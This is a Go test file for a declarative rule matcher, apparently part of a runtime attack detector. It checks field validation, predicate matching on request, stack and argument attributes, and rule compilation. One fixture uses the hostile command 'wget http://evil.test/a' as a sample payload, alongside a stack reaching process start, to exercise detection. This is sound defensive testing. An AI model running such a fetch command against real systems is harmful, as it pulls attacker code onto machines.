package declarative

import "testing"

func TestValidateAndMatchDeclarativePredicates(t *testing.T) {
	if !IsField("arg.contains") || !IsField("stack.prefix") || !IsField("request.header.x-forwarded-for") || !IsField("request.param.cmd") || !IsField("request.correlated") {
		t.Fatalf("expected all declarative fields to be recognized")
	}
	if IsField("unknown.field") {
		t.Fatalf("expected unknown.field to be rejected")
	}
	if err := ValidatePredicate("request.correlated", "==", "maybe"); err == nil {
		t.Fatalf("expected non-boolean request.correlated to fail validation")
	}
	if err := ValidatePredicate("stack", "ends_with", "Foo"); err == nil {
		t.Fatalf("expected unsupported stack operator to fail validation")
	}
	if err := ValidatePredicate("arg.matches", "==", "[unclosed"); err == nil {
		t.Fatalf("expected invalid regex to fail validation")
	}

	attrs := map[string]any{
		"payload":                "wget http://evil.test/a",
		"stack":                  []string{"com.acme.rpc.Handler.invoke", "java.lang.ProcessImpl.start"},
		"request.uri":            "/api/v1/export/run",
		"request.header.x-token": "canary-1",
		"request.correlated":     "true",
	}
	if !MatchAttributes("arg.contains", "==", "evil.test", nil, "", attrs) {
		t.Fatalf("expected arg.contains match")
	}
	if !MatchAttributes("stack.prefix", "==", "com.acme.rpc.", nil, "", attrs) {
		t.Fatalf("expected stack.prefix match")
	}
	if !MatchAttributes("request.uri", "starts_with", "/api/v1/export", nil, "", attrs) {
		t.Fatalf("expected request.uri starts_with match")
	}
	if !MatchAttributes("request.header.x-token", "==", "canary-1", nil, "", attrs) {
		t.Fatalf("expected header match")
	}
	if !MatchAttributes("request.correlated", "==", "true", nil, "", attrs) {
		t.Fatalf("expected request.correlated match")
	}
	if MatchAttributes("arg", "not_contains", "evil.test", nil, "", attrs) {
		t.Fatalf("expected arg not_contains to return false")
	}
}

func TestQuotedConjunctionInRule(t *testing.T) {
	compiled, err := CompileRule(`arg contains "research && reports" && request.uri == "/reports"`, "declarative", "log", "", nil)
	if err != nil || len(compiled) != 2 || compiled[0].Value != "research && reports" {
		t.Fatalf("%+v %v", compiled, err)
	}
}

// The case export keeps exactly the attributes rules read: an attribute is an
// input when a field of the catalog finds a value in it, or when it is a
// detail the detector reported.
func TestInputAttributesAreWhatRulesRead(t *testing.T) {
	fields := []string{"arg", "argument", "payload", "stack", "stacktrace", "request.uri", "uri", "request.method", "method", "request.query", "query", "request.correlated"}
	keys := []string{
		"arg", "payload", "command", "query", "path", "url", "expression", "class", "input_value",
		"stack", "stack_trace", "stacktrace", "frames", "request.uri", "uri", "request_uri",
		"request.method", "method", "request_method", "request.query", "request_query",
		"request.correlated", "requestControlled", "request_correlated",
		"message", "note", "client_ip", "authorization", "request.headers", "headers", "detail", "Command", "detail.", "request",
	}
	for _, key := range keys {
		read := false
		for _, field := range fields {
			read = read || MatchAttributes(field, "contains", "marker-7", nil, "", map[string]any{key: "marker-7"})
		}
		if IsInputAttribute(key) != read {
			t.Fatalf("attribute %q: input %v, read by a rule %v", key, IsInputAttribute(key), read)
		}
	}
	for _, key := range []string{"detail.command", "detail.q", "detail.a.b"} {
		if !IsInputAttribute(key) {
			t.Fatalf("expected the detail %q to be an input", key)
		}
	}
}
